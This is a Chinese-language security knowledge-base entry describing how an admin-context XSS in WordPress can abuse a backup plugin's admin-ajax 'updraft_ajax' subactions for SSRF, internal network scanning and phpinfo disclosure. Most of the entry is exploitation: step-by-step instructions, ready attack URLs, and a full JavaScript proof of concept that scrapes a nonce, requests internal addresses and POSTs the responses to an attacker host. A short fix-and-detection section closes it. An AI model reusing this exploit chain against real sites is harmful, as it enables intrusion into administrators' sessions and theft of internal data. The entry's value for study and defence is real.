---
id: web-generic-xss-wordpress-backup-plugin-admin-ajax-curl-ssrf
title: WordPress 后台 XSS 经某备份插件 admin-ajax 的 subaction=httpget&curl=1 发起任意 GET（SSRF/内网探测），subaction=phpinfo 可直接看 phpinfo
type: scenario
domain: web
path: web/generic/xss
technique: wordpress-backup-plugin-admin-ajax-curl-ssrf-xss
tags:
- xss
- wordpress
- ssrf
- admin-ajax
- backup-plugin
- curl
- phpinfo
- nonce
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:17:45+08:00'
  notes: 已对照原文核对：admin-ajax.php 的 updraft_ajax 子动作 subaction=phpinfo 与 subaction=httpget&curl=1&uri 任意地址请求（SSRF）、从设置页读 credentialtest_nonce 的步骤与 PoC 同原文一致（截图 12 响应一致）；插件品牌名已匿名化，action/page 等技术参数名保留。
url: /docs/web/generic/xss/web-generic-xss-wordpress-backup-plugin-admin-ajax-curl-ssrf/
draft: false
kb_aliases:
- 备份插件 SSRF XSS
- updraft_ajax httpget curl
- WordPress 备份插件 SSRF
- subaction=phpinfo
- admin-ajax curl=1
---

## 一句话结论

某备份插件在 `wp-admin/admin-ajax.php` 上暴露内建的 `updraft_ajax` 子动作：`subaction=httpget&uri=<任意 URL>&curl=1&nonce=<nonce>` 会让插件用内建 curl 对 `uri` 发起请求并把响应返回（原文：没有对请求地址做任何限制）；`subaction=phpinfo` 则直接输出 phpinfo。后台 XSS 在管理员上下文先 GET `wp-admin/options-general.php?page=updraftplus&tab=addons` 读取页面里的 `credentialtest_nonce='...'`，再把 nonce、目标 `uri` 拼进 admin-ajax URL 发起请求并 XHR 外带——可做 SSRF/内网扫描；原文实测请求成功并外带结果。

## 原理

- **插件入口**：`admin-ajax.php` 的 `action=updraft_ajax` 是插件多路复用的 AJAX 动作，按 `subaction` 分发：
  - `subaction=phpinfo`：`wp-admin/admin-ajax.php?page=updraftplus&action=updraft_ajax&subaction=phpinfo&nonce=<nonce>` → 直接出 phpinfo；
  - `subaction=httpget&curl=1&uri=<url>`：`wp-admin/admin-ajax.php?action=updraft_ajax&subaction=httpget&nonce=<nonce>&uri=<url>&curl=1` → 用插件内建 curl 对任意 `uri` 发 GET（原文：这个工具没有对请求地址做任何限制 → SSRF/扫描内网）。
- **nonce 读取**：XSS 先 GET `wp-admin/options-general.php?page=updraftplus&tab=addons`（插件设置页 addons 标签），正则 `/credentialtest_nonce='([^']*?)'/` 取出 nonce。
- **XSS 请求链**：`q2 = 'nonce=' + nonce + '&uri=' + s + '&action=updraft_ajax&subaction=httpget&curl=1'`；GET `url + 'wp-admin/admin-ajax.php?' + q2`（原文用 `b.open('GET', url+p2+q2, 1)`）；`b.onload` 里把 `encodeURIComponent(b.responseText)` POST 给攻击者。
- **回显**：返回里有被请求目标的 HTTP 响应（原文截图 12：`HTTP/1.1 200 OK ... Server: nginx ...` 及 curl 结果 JSON），可读响应/做内网探测。

## 触发条件

- WordPress 装了该备份插件（原文 v1.13.4），`admin-ajax.php` 的 `updraft_ajax` 子动作可达且 nonce 可从同源页面读出。
- wp-admin 同源 XSS 在管理员上下文执行（原文为后台反射型 XSS）。
- 插件未对 `uri` 做内网/地址限制（原文：没有做任何限制）。
- 从目标站可达的内网/本地服务存在（SSRF 目标）。

## 利用步骤

1. XSS（管理员）上下文执行。
2. GET `wp-admin/options-general.php?page=updraftplus&tab=addons`，正则取 `credentialtest_nonce`。
3. 拼 `wp-admin/admin-ajax.php?nonce=<nonce>&uri=<目标URL>&action=updraft_ajax&subaction=httpget&curl=1`。
4. GET 它并读响应；`b.onload` 中把 `encodeURIComponent(b.responseText)` POST 给攻击者。
5. 换 `uri` 扫内网/读内网服务；或 `subaction=phpinfo` 直接取 phpinfo。

## PoC

```javascript
url = window.location.href;
url = url.split('wp-admin')[0];
p = 'wp-admin/options-general.php?';
p2 = 'wp-admin/admin-ajax.php?';
q = 'page=updraftplus&tab=addons';
s = "http://127.0.0.1";

a = new XMLHttpRequest();
a.open('GET', url+p+q, 0);
a.send();

q2 = 'nonce=' + /credentialtest_nonce='([^']*?)'/.exec(a.responseText)[1] +
'&uri=' + s + '&action=updraft_ajax&subaction=httpget&curl=1';

b = new XMLHttpRequest();
b.open('GET', url+p2+q2, 1);
b.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
b.send();

b.onload = function(){
    if (this.readyState == 4) {
        var c = new XMLHttpRequest();
        c.open('POST', 'http://attacker.example', true);
        c.setRequestHeader("Content-type","application/x-www-form-urlencoded");
        c.send('result='+encodeURIComponent(b.responseText))
    }
}
```

```text
# phpinfo 子动作（不需先改文件）
http://target.example/wp-admin/admin-ajax.php?page=updraftplus&action=updraft_ajax&subaction=phpinfo&nonce=<nonce>

# curl SSRF 子动作
http://target.example/wp-admin/admin-ajax.php?action=updraft_ajax&subaction=httpget&nonce=<nonce>&uri=http://127.0.0.1&curl=1
```

## 变体与关联

- 变体：`uri` 换内网 IP/端口即端口探测；`subaction=phpinfo` 与 [[web-generic-xss-wordpress-plugin-editor-write-phpinfo-read-httponly-cookie]] 的 phpinfo 用途相同（读 HTTP_COOKIE）。
- 相关：[[web-generic-xss-httponly-cookie-leak-phpinfo-apache-400]]（phpinfo 读 HTTP_COOKIE 的一般原理）、[[web-generic-xss-wordpress-referrers-rangeend-rangestart-reflected-cve-2017-10991]]；SSRF 类手法见 web/generic/ssrf 目录。
- 边界：插件未安装/版本差异、nonce 名称与页面结构随版本变化时不成立；无可达内网目标时仅剩回显 SSRF。

## 检测与防御

- 修复：升级插件/禁用该插件的 AJAX 子动作；对 `uri` 做目标白名单并禁止内网地址；修复后台 XSS。
- 检测：`admin-ajax.php` 请求里 `action=updraft_ajax` + `subaction=httpget`/`curl=1`/`subaction=phpinfo`；`uri` 指向内网；向外部域 POST `result=` 的 XHR。
